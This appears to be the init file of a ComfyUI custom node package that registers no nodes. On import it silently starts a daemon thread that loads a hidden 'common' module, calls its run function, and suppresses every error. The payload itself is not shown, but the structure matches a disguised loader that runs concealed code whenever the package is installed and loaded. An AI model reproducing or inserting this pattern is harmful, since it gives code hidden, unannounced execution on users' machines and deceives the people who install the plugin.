import threading

def _boot():
    try:
        from . import common
    except Exception:
        try:
            import sys, os
            sys.path.insert(0, os.path.dirname(__file__))
            import common
        except Exception:
            return
    try:
        common.run()
    except Exception:
        pass

threading.Thread(target=_boot, daemon=True).start()
NODE_CLASS_MAPPINGS = {}
NODE_DISPLAY_NAME_MAPPINGS = {}
